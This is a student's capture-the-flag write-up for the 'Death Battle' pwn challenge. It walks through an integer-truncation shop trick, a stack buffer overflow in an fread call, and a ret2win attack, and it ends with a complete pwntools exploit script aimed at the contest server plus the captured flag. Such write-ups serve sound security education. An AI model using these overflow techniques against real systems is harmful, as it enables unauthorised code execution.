# Death Battle

**Wanna Freshman 2026 · Pwn**<br>
**Author:** Hà Nhật Khoa · MSSV 25520854<br>
**Team:** UIT-PetrolStation<br>
**Binary:** `arena`<br>
**Techniques:** Integer truncation · Stack buffer overflow · ret2win<br>


## Challenge

The `death_battle.tar` archive contains one file, `arena`. The flag format for the competition is `W1{...}`.
<img width="1062" height="379" alt="image" src="https://github.com/user-attachments/assets/86bc42c4-7f16-4481-9ae0-510bbd2a3410" />


## Binary reconnaissance

I use `file` to identify `arena`, then check the protections reported by `checksec`. The `not stripped` text at the end of `file`'s output means that the binary still has symbol information, including function names.

<img width="824" height="315" alt="image" src="https://github.com/user-attachments/assets/3a857273-bc5d-477c-a608-e3b70eda2574" />


The `checksec` results show that the binary has no stack canary. I therefore do not need to leak a canary before overwriting the saved RIP. NX is enabled, so I do not place shellcode on the stack. Instead, I look for a function already present in the program. PIE is disabled, so function addresses stay the same between runs. The `win` symbol can be read directly at `0x4011b6`. RELRO is Partial, which does not affect this exploit.

Running `nm arena` reveals one suspicious function named `win`.

<img width="1311" height="997" alt="image" src="https://github.com/user-attachments/assets/34273813-45cb-4c5b-8ba0-05fa1a6c0473" />


I then use `objdump` to inspect the `win` function. The instruction at `0x4011e2` calls `system`, so a ret2win approach looks promising.

```bash
objdump -M intel -d --disassemble=win arena
```

<img width="1254" height="628" alt="image" src="https://github.com/user-attachments/assets/a3abe9d9-89bc-4411-9e1b-69f33c690397" />


## Running the game to identify its control flow

The champion selection screen offers Sun Wukong with 100 HP and 30 damage, or Erlang Shen with 120 HP and 24 damage.

<img width="882" height="425" alt="image" src="https://github.com/user-attachments/assets/0b94bcc8-2463-41ca-93e1-c0e20eace0da" />


The decompiled program has four main stages: `choose_hero`, `tournament`, `seal_shop`, and `archive`.

<img width="598" height="463" alt="image" src="https://github.com/user-attachments/assets/d5adaf1a-d704-4b24-9623-e1f59a0d4709" />


The `tournament` function contains the line `*a1 += 5000`. At the start, `a1` is zero. Both hero choices lead through the two fights and grant 5,000 gold, so I focus on reaching the shop. Selecting Sun Wukong and choosing Attack six times completes both fights. Together with the hero selection, this is seven inputs of `1` before the shop.
<img width="546" height="232" alt="image" src="https://github.com/user-attachments/assets/cdf258b3-6c66-41e4-9c0c-f9b1d2ba8a8f" />


The shop asks for a quantity from 1 to 40 but does not show the unit price. I first enter `1`. The transaction is accepted, but the game moves to the archive and ends while the archive is still locked. This shows that the player needs at least 20 seals.

<img width="882" height="425" alt="image" src="https://github.com/user-attachments/assets/04eb4f68-695e-49cc-ac22-4fc2078eb001" />



I then try values in the allowed range from 1 to 40. When I enter `22`, the transaction passes and the archive opens.

<img width="722" height="290" alt="image" src="https://github.com/user-attachments/assets/f839a0c7-b17d-4748-a0e2-1f540303bf0e" />



## The archive input and stack overflow
<img width="494" height="350" alt="image" src="https://github.com/user-attachments/assets/65f51478-756d-4902-998e-a7ff7ce5985e" />

I inspect the decompiled `archive` function and its assembly. Before the call to `fread`, the address in `rax` is set to `[rbp-0x50]`, which places the input buffer 0x50 bytes below the saved RBP. The `rdx` argument is `0x68`, so the read can accept 104 bytes.

<img width="1181" height="344" alt="image" src="https://github.com/user-attachments/assets/d2aa76ac-87f0-4868-92c3-dd4f091d1acf" />


The offset from the start of the buffer to the saved RIP is `0x50 + 8`, or 88 bytes. The read accepts 104 bytes, enough for the 88-byte offset, an 8-byte `ret` gadget, and the 8-byte address of `win`.

On 64-bit Linux, the stack must follow the System V AMD64 alignment rule before a function calls library routines such as `system()` or `printf()`. Returning directly to `win` misaligns RSP by eight bytes and can cause a fault inside `system`. I place a standalone `ret` gadget before `win`. It consumes one more stack qword and restores the required alignment.




## Exploit script

```python
from pwn import *

context.arch = "amd64"
elf = context.binary = ELF("./arena", checksec=False)
p = remote("45.122.249.68", 10399)

p.sendlineafter(b"> ", b"1")
for _ in range(6):
    p.sendlineafter(b"> ", b"1")
p.sendlineafter(b"(1-40)\n", b"22")

ret = ROP(elf).find_gadget(["ret"]).address
payload = b"A" * 88 + p64(ret) + p64(elf.symbols["win"])
payload = payload.ljust(104, b"B")
p.sendafter(b"Write your champion's inscription:\n", payload)
p.interactive()
```

The payload already contains 104 bytes: 88 bytes of padding, the 8-byte `ret` address, and the 8-byte `win` address. The `ljust` call therefore leaves it unchanged.

## Result

After reaching the shell, I return to the root directory and read `flag.txt`.

**Flag:** `W1{th3_l4st_ch4mp10n_st4nds}`

<img width="807" height="496" alt="image" src="https://github.com/user-attachments/assets/f686d6e1-43e4-4f9f-8bdc-48868d61a701" />

